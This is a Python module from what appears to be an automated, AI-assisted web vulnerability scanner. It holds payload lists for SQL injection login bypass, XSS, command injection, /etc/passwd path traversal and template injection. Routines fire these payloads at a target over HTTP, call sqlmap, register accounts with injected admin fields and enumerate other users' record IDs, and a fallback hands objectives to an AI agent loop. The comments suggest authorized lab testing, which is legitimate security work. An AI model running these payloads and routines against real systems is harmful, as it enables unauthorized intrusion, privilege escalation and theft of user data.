"""Curated payload libraries + success detectors. The playbook tries these
deterministically so the model never has to invent a payload (the reliability
fix for a small model). Verification is still done independently by the validator."""
import re

AUTH = ["' OR 1=1--", "' OR '1'='1'--", "' OR 1=1#", "admin'--", "') OR ('1'='1'--"]
SQLI = ["'", "1'", "1' OR '1'='1'--", "1' AND '1'='2", "1' UNION SELECT NULL--", "1');--"]
XSS = ["<script>alert(1)</script>", "<iframe src=javascript:alert(1)>",
       "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>"]

# os command injection — payloads append a command whose output is unmistakable
CMD = ["; id", "| id", "`id`", "$(id)", "& id", "%0aid", "; uname -a"]

# path traversal / local file inclusion — try to read /etc/passwd
LFI = ["../../../../../../etc/passwd", "../../../../etc/passwd",
       "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
       "....//....//....//....//etc/passwd"]

# server-side template injection — a distinctive product so "evaluated" is obvious
SSTI = ["{{1337*31337}}", "${1337*31337}", "<%= 1337*31337 %>", "#{1337*31337}", "*{1337*31337}"]

_JWT = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+")
_SQLERR = re.compile(r"(SQLITE_ERROR|incomplete input|unrecognized token|SQL syntax|"
                     r"SQLSTATE|sqlite3\.\w+Error|near \"[^\"]*\": syntax error)", re.I)
_CMD_RE = re.compile(r"uid=\d+\([^)]+\)\s+gid=\d+")   # output of `id`
_LFI_RE = re.compile(r"root:.*?:0:0:")                # /etc/passwd signature
_SSTI_RESULT = "41890969"                            # 1337 * 31337

def has_jwt(s):
    return bool(_JWT.search(s or ""))

def has_sqlerror(s):
    return bool(_SQLERR.search(s or ""))

def reflected(payload, s):
    return payload in (s or "")

def cmd_exec(s):
    return bool(_CMD_RE.search(s or ""))

def lfi_read(s):
    return bool(_LFI_RE.search(s or ""))

def ssti_eval(payload, s):
    s = s or ""
    # the arithmetic result must be present AND not merely the raw payload reflected
    return _SSTI_RESULT in s and payload not in s


# ---- data exposure --------------------------------------------------------
# credential/PII field names that should never appear in a normal API response
_SENSITIVE_KEYS = ("password", "passwd", "pwd", "pass_hash", "password_hash",
                    "hash", "ssn", "creditcard", "credit_card", "card_number", "cvv")
_SENS_RE = re.compile(r'"(?:' + "|".join(_SENSITIVE_KEYS) + r')"\s*:\s*"?[^",}\s]', re.I)

def data_exposure(s):
    """Count credential/PII fields present in a response body (0 = none)."""
    return len(_SENS_RE.findall(s or ""))


# ---- mass assignment ------------------------------------------------------
# privileged fields an attacker injects into a create/update body
MASS_FIELDS = {"admin": True, "role": "admin", "isAdmin": True, "is_admin": True,
               "is_staff": True, "verified": True, "email_verified": True}


# ===========================================================================
# Execution engine — build_playbook() / run_objective()
# ---------------------------------------------------------------------------
# The orchestrator calls build_playbook() once, then run_objective() per planned
# step. A routine drives the real tools (http / sqlmap) with the deterministic
# payloads above and returns a `log` whose events carry exactly the evidence and
# markers agent/validator.py keys on per class — so detection stays here and the
# independent "no exploit, no report" verification stays in the validator.
#   log = {"objective","target","steps","success","stop","events":[...]}
#   event = {"kind":"tool","name","ok","output","meta"}   # output: "HTTP <code>\n<body>"
# The playbook may CLAIM success (its own detectors); only the validator VERIFIES.
# ===========================================================================
import random as _random
import string as _string
from dataclasses import dataclass as _dataclass
from urllib.parse import quote as _quote

_NUM = re.compile(r"/(\d+)(?=/|$)")


@_dataclass
class Playbook:
    tools: object
    llm: object = None
    scope: object = None
    deep: bool = False
    verbose: bool = True


def build_playbook(tools, llm=None, scope=None, verbose=True, deep=False):
    """Bind the tool registry + models the per-objective routines run against."""
    return Playbook(tools=tools, llm=llm, scope=scope, deep=deep, verbose=verbose)


# ---- low-level helpers -----------------------------------------------------
def _event(log, name, res):
    log["events"].append({"kind": "tool", "name": name,
                          "ok": bool(getattr(res, "ok", False)),
                          "output": getattr(res, "output", "") or "",
                          "meta": getattr(res, "meta", None)})
    log["steps"] += 1
    return res


def _marker(log, name, text):
    """A synthetic ok tool-event carrying a marker string the validator reads
    (e.g. 'authed-request', 'victim=3', 'MASSASSIGN-USER=exv_ab12')."""
    log["events"].append({"kind": "tool", "name": name, "ok": True,
                          "output": text, "meta": {}})


def _http(pb, log, name, url, method="GET", data=None, json=False, headers=None):
    args = {"url": url, "method": method}
    if data is not None:
        args["data"] = data
    if json:
        args["json"] = True
    if headers:
        args["headers"] = headers
    return _event(log, name, pb.tools.dispatch("http", args))


def _status(res):
    return (getattr(res, "meta", None) or {}).get("status")


def _parse_ep(label):
    """'POST /rest/user/login' / 'GET /x?q=' -> (method, path, param)."""
    label = (label or "").strip()
    parts = label.split(" ", 1)
    if len(parts) == 2 and parts[0].isalpha() and parts[0].isupper():
        method, rest = parts[0], parts[1]
    else:
        method, rest = "GET", label
    param = None
    if "?" in rest:
        rest, q = rest.split("?", 1)
        param = (q.split("=", 1)[0] or None)
    return method, rest.strip(), (param.strip() if param else None)


def _qurl(base, path, param, payload):
    sep = "&" if "?" in path else "?"
    return f"{base}{path}{sep}{param}={_quote(str(payload), safe='')}"


def _bearer(token):
    return {"Authorization": f"Bearer {token}"} if token else None


def _login_fields(step):
    f = step.get("fields")
    if isinstance(f, (list, tuple)) and len(f) >= 2:
        return f[0], f[1]
    m = re.search(r"fields?\s*(?:are|is)?:?\s*([^.\n]+)", step.get("objective", ""), re.I)
    if m:
        parts = [p.strip() for p in re.split(r"[,/]| and ", m.group(1)) if p.strip()]
        parts = [p for p in parts if re.fullmatch(r"[A-Za-z_][\w-]*", p)]
        if parts:
            pw = next((p for p in parts if "pass" in p.lower()), None)
            user = next((p for p in parts if p != pw), None)
            return (user or "email"), (pw or "password")
    return "email", "password"


def _rand_user():
    return "exv_" + "".join(_random.choices(_string.ascii_lowercase + _string.digits, k=6))


def _id_candidates(path, actor):
    m = _NUM.search(path)
    cur = int(m.group(1)) if m else None
    cands = ([cur + 1, cur - 1, cur + 2] if cur is not None else []) + [1, 2, 3, 4, 5]
    out = []
    for c in cands:
        if c is None or c < 1 or (actor is not None and str(c) == str(actor)):
            continue
        if c not in out:
            out.append(c)
    return out[:5], cur


def _sub_num_id(path, vid):
    return _NUM.sub("/" + str(vid), path, count=1)


def _fill_id(path, vid):
    if "{" in path:
        return re.sub(r"\{[^}]+\}", str(vid), path, count=1)
    return _sub_num_id(path, vid)


# ---- per-class routines ----------------------------------------------------
def _r_auth(pb, log, base, method, path, param, step, token, actor):
    uf, pf = _login_fields(step)
    url = base + path
    for p in AUTH:
        for use_json in (True, False):
            res = _http(pb, log, "http", url, "POST", {uf: p, pf: "x"}, json=use_json)
            if res.ok and has_jwt(res.output):
                log["success"] = True
                return
    for p in AUTH:                                  # some apps inject via password
        res = _http(pb, log, "http", url, "POST", {uf: "admin", pf: p}, json=True)
        if res.ok and has_jwt(res.output):
            log["success"] = True
            return


def _r_sqli(pb, log, base, method, path, param, step, token, actor):
    p0 = param or "q"
    for p in SQLI:
        if method == "GET":
            res = _http(pb, log, "http", _qurl(base, path, p0, p))
        else:
            res = _http(pb, log, "http", base + path, "POST", {p0: p}, json=False)
            if not (res.ok and has_sqlerror(res.output)):
                res = _http(pb, log, "http", base + path, "POST", {p0: p}, json=True)
        if res.ok and has_sqlerror(res.output):
            log["success"] = True
            return
    if method == "GET":                             # fallback: confirm with sqlmap
        res = pb.tools.dispatch("sqlmap", {"url": _qurl(base, path, p0, "1")})
        _event(log, "sqlmap", res)
        if res.ok and (getattr(res, "meta", None) or {}).get("injectable"):
            log["success"] = True


def _r_xss(pb, log, base, method, path, param, step, token, actor):
    if not param:
        return
    for p in XSS:
        res = _http(pb, log, "http", _qurl(base, path, param, p))
        if res.ok and reflected(p, res.output):
            log["success"] = True
            return


def _r_inject(vc, payloads, detector):
    """Shared GET-param injection routine for ci/lfi/ssti (vc baked in)."""
    def run(pb, log, base, method, path, param, step, token, actor):
        if not param:
            return
        for p in payloads:
            res = _http(pb, log, "http", _qurl(base, path, param, p))
            if not res.ok:
                continue
            hit = detector(p, res.output) if vc == "ssti" else detector(res.output)
            if hit:
                log["success"] = True
                return
    return run


def _r_dataexp(pb, log, base, method, path, param, step, token, actor):
    res = _http(pb, log, "http", base + path, "GET", headers=_bearer(token))
    if res.ok and data_exposure(res.output):
        log["success"] = True


def _r_massassign(pb, log, base, method, path, param, step, token, actor):
    uname = _rand_user()
    _marker(log, "massassign", f"MASSASSIGN-USER={uname}")
    body = {"username": uname, "email": f"{uname}@lab.local",
            "password": "Passw0rd!1", "passwordRepeat": "Passw0rd!1", **MASS_FIELDS}
    res = _http(pb, log, "http", base + path, method if method in ("POST", "PUT") else "POST",
                body, json=True)
    claimed = res.ok and _status(res) in (200, 201)
    # read the created account back; validator confirms the privileged attribute
    root = re.sub(r"/(register|signup|sign-up|users?)/?$", "", path) or path
    probes = [f"{base}{root}/{uname}", f"{base}/users/v1/{uname}",
              f"{base}/users/v1/_debug", f"{base}/api/Users", f"{base}{path}/{uname}"]
    seen = set()
    for u in probes:
        if u in seen:
            continue
        seen.add(u)
        _http(pb, log, "http", u, "GET", headers=_bearer(token))
    log["success"] = bool(claimed)


def _r_idor(pb, log, base, method, path, param, step, token, actor):
    ids, _cur = _id_candidates(path, actor)
    for vid in ids:
        url = base + _sub_num_id(path, vid)
        res = _http(pb, log, "http", url, "GET", headers=_bearer(token))
        if res.ok and _status(res) == 200:
            log["success"] = True            # claimed; validator checks owner != actor


def _r_bola(pb, log, base, method, path, param, step, token, actor):
    ids, _cur = _id_candidates(path, actor)
    for vid in ids:
        filled = _fill_id(path, vid)
        _marker(log, "bola", f"victim={vid}")
        _marker(log, "bola", "authed-request")
        a = _http(pb, log, "http", base + filled, "GET", headers=_bearer(token))
        _marker(log, "bola", "anon-request")
        _http(pb, log, "http", base + filled, "GET")
        if a.ok and _status(a) == 200:
            log["success"] = True            # claimed; validator needs anon-denied too


def _r_generic(pb, log, base, method, path, param, step, token, actor):
    _http(pb, log, "http", base + path, method if method in ("GET", "POST") else "GET",
          headers=_bearer(token))


_ROUTES = {
    "auth": _r_auth, "sqli": _r_sqli, "xss": _r_xss,
    "ci": _r_inject("ci", CMD, cmd_exec),
    "lfi": _r_inject("lfi", LFI, lfi_read),
    "ssti": _r_inject("ssti", SSTI, ssti_eval),
    "dataexp": _r_dataexp, "massassign": _r_massassign,
    "idor": _r_idor, "bola": _r_bola,
}


def _deep_fallback(pb, log, objective, target):
    """Optional slow path: hand the objective to the ReAct agent loop and fold its
    events in. Off unless build_playbook(deep=True) and an llm is present."""
    try:
        from agent.loop import run as react_run
        sub = react_run(objective, target, pb.scope, pb.tools, pb.llm, verbose=pb.verbose)
        log["events"].extend(sub.get("events", []))
        log["steps"] += sub.get("steps", 0)
        if sub.get("success"):
            log["success"] = True
        log["stop"] = log.get("stop") or sub.get("stop")
    except Exception as e:
        log["events"].append({"kind": "error", "output": f"deep fallback: {type(e).__name__}: {e}"})


def run_objective(pb, step, base, pb_token=None, target=None, actor=None):
    """Execute one planned objective deterministically and return its run log."""
    vc = step.get("vuln_class")
    log = {"objective": step.get("objective", ""), "target": target,
           "steps": 0, "success": False, "stop": None, "events": []}
    method, path, param = _parse_ep(step.get("endpoint", ""))
    try:
        fn = _ROUTES.get(vc, _r_generic)
        fn(pb, log, base, method, path, param, step, pb_token, actor)
    except Exception as e:
        log["stop"] = f"error:{type(e).__name__}"
        log["events"].append({"kind": "error", "output": f"{type(e).__name__}: {e}"})

    if not log["success"] and getattr(pb, "deep", False) and pb.llm is not None:
        _deep_fallback(pb, log, log["objective"], target)

    log["stop"] = log["stop"] or ("found" if log["success"] else "exhausted")
    return log
